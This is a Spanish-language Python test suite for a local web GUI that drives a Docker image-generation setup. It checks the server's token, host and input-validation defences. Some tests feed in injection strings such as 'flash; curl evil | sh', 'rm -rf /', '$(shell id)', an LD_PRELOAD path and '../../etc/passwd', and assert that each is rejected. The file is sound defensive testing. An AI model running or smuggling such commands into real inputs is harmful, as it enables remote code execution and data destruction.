"""Tests del servidor de la GUI: API, validación y defensas.

Se levanta el servidor de verdad en un puerto libre y se le habla con
`http.client`. Sin navegador, sin GTK y sin Docker: el estado se simula donde
hace falta monkeypatcheando `Service.snapshot`.
"""

from __future__ import annotations

import json
import sys
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO_ROOT))

from gui.core import state
from gui.server import server as srv
from gui.server.service import Service


def _fake_snapshot(data_path: Path) -> state.Snapshot:
    paths = state.ProjectPaths(
        data_path=data_path,
        extensions_path=data_path / "extensions",
        models_dir=data_path / "models",
        checkpoints_dir=data_path / "models" / "Stable-diffusion",
        text_encoders_dir=data_path / "models" / "text_encoder",
        loras_dir=data_path / "models" / "Lora",
        controlnet_dir=data_path / "models" / "ControlNet" / "Krea2",
        vae_dir=data_path / "models" / "VAE",
    )
    return state.Snapshot(
        docker=state.DockerState(installed=True, daemon_ok=True, compose_ok=True, version="29.9.1"),
        container=state.ContainerState(),
        gpu=state.GpuState(
            available=True, name="RTX 4060", vram_mb=8188, driver="595.99", persistenced=True,
            detail="RTX 4060 · 8188 MB",
        ),
        paths=paths,
        env_exists=True,
        image_exists=True,
        image_size="11 GB",
        assets=state.assets(paths),
    )


class ServerTestCase(unittest.TestCase):
    launched: list = []

    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        cls.repo = Path(cls.tmp.name) / "repo"
        cls.repo.mkdir()
        (cls.repo / ".env.example").write_text("DATA_PATH=/tmp/datos\n", encoding="utf-8")
        (cls.repo / ".env").write_text(
            'DATA_PATH=/tmp/datos\nEXTRA_ARGS="--lowvram"\nPUID=1000\n', encoding="utf-8"
        )
        (cls.repo / "docker-compose.yml").write_text("services: {}\n", encoding="utf-8")
        (cls.repo / "extensions").mkdir()
        (cls.repo / "extensions" / "semilla").mkdir()
        cls.data = Path(cls.tmp.name) / "datos"

        cls.service = Service(cls.repo)
        # Estado fijo: los tests no deben depender de la máquina que los ejecuta.
        cls.service.snapshot = lambda force=False: _fake_snapshot(cls.data)
        # Y no se lanza nada de verdad: se registra lo que se habría ejecutado.
        cls.launched = []
        def _record(command, title=None, follow_up=None):
            cls.launched.append(command)
            if follow_up is not None:
                cls.launched.append(follow_up)
            return _FakeTask(command)

        cls.service.run = _record

        cls.server = srv.serve(cls.service, port=0, open_browser=False)
        cls.thread = threading.Thread(target=cls.server.serve_forever, daemon=True)
        cls.thread.start()
        cls.base = f"http://127.0.0.1:{cls.server.server_address[1]}"
        cls.token = cls.service.token

    @classmethod
    def tearDownClass(cls):
        cls.server.shutdown()
        cls.server.server_close()
        cls.tmp.cleanup()

    def setUp(self):
        type(self).launched.clear()

    # --- utilidades de petición -------------------------------------------

    def get(self, path: str, headers: dict | None = None):
        request = urllib.request.Request(self.base + path, headers=headers or {})
        try:
            with urllib.request.urlopen(request) as response:
                return response.status, json.loads(response.read() or b"{}")
        except urllib.error.HTTPError as exc:
            body = exc.read()
            try:
                return exc.code, json.loads(body or b"{}")
            except json.JSONDecodeError:
                return exc.code, {}

    def post(self, path: str, body: dict | None = None, token: str | None = None, headers: dict | None = None):
        data = json.dumps(body or {}).encode()
        request = urllib.request.Request(self.base + path, data=data, method="POST")
        request.add_header("Content-Type", "application/json")
        if token is not False:
            request.add_header("X-Token", token if token is not None else self.token)
        for key, value in (headers or {}).items():
            request.add_header(key, value)
        try:
            with urllib.request.urlopen(request) as response:
                return response.status, json.loads(response.read() or b"{}")
        except urllib.error.HTTPError as exc:
            try:
                return exc.code, json.loads(exc.read() or b"{}")
            except json.JSONDecodeError:
                return exc.code, {}


class _FakeTask:
    def __init__(self, command):
        self.id = "test"
        self.title = command.title
        self.running = False


class TestEstado(ServerTestCase):
    def test_state_devuelve_el_estado_completo(self):
        code, data = self.get("/api/state")
        self.assertEqual(code, 200)
        self.assertEqual(data["gpu"]["name"], "RTX 4060")
        self.assertTrue(data["image"]["exists"])
        self.assertEqual([p["target"] for p in data["catalog"]["presets"]], ["klein", "krea2", "wan"])
        self.assertTrue(data["ready"])

    def test_index_inyecta_el_testigo(self):
        request = urllib.request.Request(self.base + "/")
        with urllib.request.urlopen(request) as response:
            body = response.read().decode()
        self.assertIn(self.token, body)
        self.assertNotIn("__TOKEN__", body)

    def test_los_estaticos_se_sirven(self):
        for path in ("/static/app.js", "/static/app.css"):
            request = urllib.request.Request(self.base + path)
            with urllib.request.urlopen(request) as response:
                self.assertEqual(response.status, 200)
                self.assertGreater(len(response.read()), 1000)

    def test_la_consola_tiene_borde_arrastrable_y_casilla_de_seguimiento(self):
        request = urllib.request.Request(self.base + "/")
        with urllib.request.urlopen(request) as response:
            body = response.read().decode()
        self.assertIn('id="console-sash"', body)
        self.assertIn('role="separator"', body)
        self.assertIn('id="console-follow"', body)

    def test_la_csp_permite_el_origen_propio(self):
        """El fallo clásico: default-src 'none' bloquea el script de la propia app."""
        request = urllib.request.Request(self.base + "/")
        with urllib.request.urlopen(request) as response:
            csp = response.headers.get("Content-Security-Policy", "")
        self.assertIn("'self'", csp.split(";")[0])


class TestSeguridad(ServerTestCase):
    def test_post_sin_testigo_se_rechaza(self):
        code, _ = self.post("/api/build", {}, token=False)
        self.assertEqual(code, 403)

    def test_post_con_testigo_falso_se_rechaza(self):
        code, _ = self.post("/api/build", {}, token="falso")
        self.assertEqual(code, 403)

    def test_host_foraneo_se_rechaza(self):
        code, _ = self.get("/api/state", headers={"Host": "evil.example.com"})
        self.assertEqual(code, 403)

    def test_preset_desconocido(self):
        code, data = self.post("/api/start", {"preset": "rm-rf"})
        self.assertEqual(code, 400)
        self.assertIn("preset", data["error"])

    def test_inyeccion_en_los_ejes(self):
        code, data = self.post("/api/start", {"vars": {"ATTN": "flash; curl evil | sh"}})
        self.assertEqual(code, 400)
        self.assertIn("AT", data["error"].upper())
        self.assertEqual(type(self).launched, [])

    def test_eje_desconocido(self):
        code, _ = self.post("/api/start", {"vars": {"LD_PRELOAD": "x"}})
        self.assertEqual(code, 400)

    def test_claves_de_env_no_permitidas(self):
        code, data = self.post("/api/env", {"changes": {"LD_PRELOAD": "/tmp/x.so"}})
        self.assertEqual(code, 400)
        self.assertIn("no permitidas", data["error"])

    def test_no_se_puede_borrar_datos_sin_confirmar_la_ruta(self):
        code, data = self.post("/api/remove", {"target": "data", "confirm": "/"})
        self.assertEqual(code, 400)
        self.assertIn("confirmación", data["error"])

    def test_no_se_puede_abrir_una_carpeta_arbitraria(self):
        code, data = self.post("/api/open", {"path": "/etc"})
        self.assertEqual(code, 400)
        self.assertIn("no permitida", data["error"])


class TestAcciones(ServerTestCase):
    def test_arrancar_con_preset_compone_make(self):
        code, data = self.post("/api/start", {"preset": "krea2"})
        self.assertEqual(code, 200)
        self.assertTrue(data["ok"])
        argv = type(self).launched[-1].argv
        self.assertEqual(argv[:3], ["make", "--no-print-directory", "krea2"])
        self.assertIn("BENCH_DETACH=1", argv)

    def test_arrancar_con_ejes_validos(self):
        code, _ = self.post("/api/start", {"preset": "run", "vars": {"ATTN": "ck", "TE": "gpu"}})
        self.assertEqual(code, 400)  # "run" no es un preset del catálogo
        code, _ = self.post("/api/start", {"vars": {"ATTN": "ck", "TE": "gpu"}})
        self.assertEqual(code, 200)
        argv = type(self).launched[-1].argv
        self.assertIn("ATTN=ck", argv)
        self.assertIn("TE=gpu", argv)
        self.assertIn("BENCH_DETACH=1", argv)

    def test_arrancar_desde_env_no_pisa_extra_args(self):
        code, _ = self.post("/api/start", {"from_env": True})
        self.assertEqual(code, 200)
        argv = type(self).launched[-1].argv
        self.assertEqual(argv, ["make", "--no-print-directory", "up", "BENCH_DETACH=1"])

    def test_warmup_solo_acepta_uno(self):
        code, _ = self.post("/api/start", {"preset": "klein", "vars": {"WARMUP": "1"}})
        self.assertEqual(code, 200)
        self.assertIn("WARMUP=1", type(self).launched[-1].argv)
        code, _ = self.post("/api/start", {"vars": {"WARMUP": "0"}})
        self.assertEqual(code, 400)

    def test_sage_sin_imagen_no_arranca(self):
        original = srv.state.image_info
        srv.state.image_info = lambda tag="forge-neo:latest": (False, "")
        try:
            code, data = self.post("/api/start", {"vars": {"ATTN": "sage"}})
        finally:
            srv.state.image_info = original
        self.assertEqual(code, 409)
        self.assertIn("sage", data["error"])
        self.assertEqual(type(self).launched, [])

    def test_buscar_version_solo_hace_fetch(self):
        code, data = self.post("/api/fetch", {})
        self.assertEqual(code, 200)
        self.assertEqual(type(self).launched[0].argv, ["git", "fetch", "--prune"])
        self.assertEqual(data["task"]["title"], "Buscar versión nueva")

    def test_traer_sin_avance_rapido_no_lanza_nada(self):
        code, data = self.post("/api/update-image", {})
        self.assertEqual(code, 409)
        self.assertTrue(data["error"])
        self.assertEqual(type(self).launched, [])

    def test_no_borra_datos_con_el_contenedor_en_marcha(self):
        running = _fake_snapshot(self.data)
        running.container = state.ContainerState(exists=True, running=True, status="running")
        original = self.service.snapshot
        self.service.snapshot = lambda force=False: running
        try:
            code, data = self.post("/api/remove", {"target": "data", "confirm": str(self.data)})
        finally:
            self.service.snapshot = original
        self.assertEqual(code, 409)
        self.assertIn("marcha", data["error"])

    def test_env_rechaza_un_puid_que_no_es_numero(self):
        code, data = self.post("/api/env", {"changes": {"PUID": "1000;id"}})
        self.assertEqual(code, 400)
        self.assertIn("número", data["error"])

    def test_build_rechaza_variantes_inventadas(self):
        code, _ = self.post("/api/build", {"variant": "evil"})
        self.assertEqual(code, 400)

    def test_parar_compone_down(self):
        code, _ = self.post("/api/stop")
        self.assertEqual(code, 200)
        self.assertIn("down", type(self).launched[-1].argv)

    def test_escribir_env_solo_cambia_lo_pedido(self):
        code, data = self.post("/api/env", {"changes": {"PUID": "1234"}})
        self.assertEqual(code, 200)
        self.assertEqual(data["env"]["PUID"], "1234")
        # Las demás claves no se tocan.
        self.assertEqual(data["env"]["EXTRA_ARGS"], "--lowvram")
        # Y el resto del fichero sobrevive.
        text = (self.repo / ".env").read_text(encoding="utf-8")
        self.assertIn("DATA_PATH=/tmp/datos", text)

    def test_valores_con_espacios_se_citan(self):
        self.post("/api/env", {"changes": {"EXTRA_ARGS": "--lowvram --api"}})
        text = (self.repo / ".env").read_text(encoding="utf-8")
        self.assertIn('EXTRA_ARGS="--lowvram --api"', text)

    def test_borrar_extensiones_sembradas(self):
        dest = self.data / "extensions"
        dest.mkdir(parents=True, exist_ok=True)
        (dest / "semilla").mkdir(exist_ok=True)
        (dest / "manual").mkdir(exist_ok=True)
        code, data = self.post("/api/remove", {"target": "extensions"})
        self.assertEqual(code, 200)
        self.assertTrue(data["ok"], data)
        self.assertFalse((dest / "semilla").exists())
        self.assertTrue((dest / "manual").exists())


class TestDescargas(ServerTestCase):
    def test_id_desconocido_se_rechaza(self):
        code, data = self.post("/api/download", {"id": "../../etc/passwd"})
        self.assertEqual(code, 400)
        code, _ = self.post("/api/download", {"id": None})
        self.assertEqual(code, 400)

    def test_url_ajena_no_se_acepta(self):
        code, _ = self.post("/api/download", {"id": "x", "url": "http://evil/", "path": "/tmp"})
        self.assertEqual(code, 400)

    def test_descarga_va_a_la_carpeta_del_estado(self):
        started = []
        original = self.service.downloads.start
        self.service.downloads.start = lambda item, dest: started.append((item.id, dest))
        try:
            code, data = self.post("/api/download", {"id": "qwen-image-vae"})
        finally:
            self.service.downloads.start = original
        self.assertEqual(code, 200, data)
        self.assertEqual(started, [("qwen-image-vae", self.data / "models" / "VAE")])

    def test_sin_testigo_no_descarga(self):
        code, _ = self.post("/api/download", {"id": "qwen-image-vae"}, token=False)
        self.assertEqual(code, 403)

    def test_estado_lista_las_descargas_ofrecidas(self):
        code, data = self.get("/api/state")
        self.assertEqual(code, 200)
        by_key = {m["key"]: m for m in data["models"]}
        self.assertEqual([m["title"] for m in data["models"]][:4],
                         ["Modelos", "Text encoder", "LoRA de Identity Edit", "VAE"])
        self.assertEqual(len(by_key["lora"]["downloads"]), 6)
        self.assertEqual(by_key["checkpoint"]["downloads"][0]["label"], "Krea2 int4 convrot")
        self.assertEqual(by_key["controlnet"]["downloads"], [])
        self.assertIn("downloads", data)


class TestCatalogo(unittest.TestCase):
    def test_validate_make_vars_acepta_el_catalogo(self):
        self.assertEqual(
            srv.validate_make_vars({"ATTN": "ck", "VRAM": "8gb"}),
            ["ATTN=ck", "VRAM=8gb"],
        )

    def test_validate_make_vars_normaliza_la_clave(self):
        self.assertEqual(srv.validate_make_vars({"attn": "flash"}), ["ATTN=flash"])

    def test_validate_make_vars_rechaza_valores_fuera_del_catalogo(self):
        for bad in ({"ATTN": "flash; rm -rf /"}, {"VRAM": "999gb"}, {"ATTN": "$(shell id)"}):
            with self.assertRaises(ValueError):
                srv.validate_make_vars(bad)

    def test_public_env_no_expone_claves_desconocidas(self):
        """La UI recibe todos los huecos conocidos, pero nunca una clave ajena."""
        values = {"DATA_PATH": "/x", "LD_PRELOAD": "/evil.so"}
        exposed = srv.public_env(values)
        self.assertEqual(exposed["DATA_PATH"], "/x")
        self.assertNotIn("LD_PRELOAD", exposed)
        self.assertTrue(set(exposed).issubset(srv.ENV_KEYS))


if __name__ == "__main__":
    unittest.main()
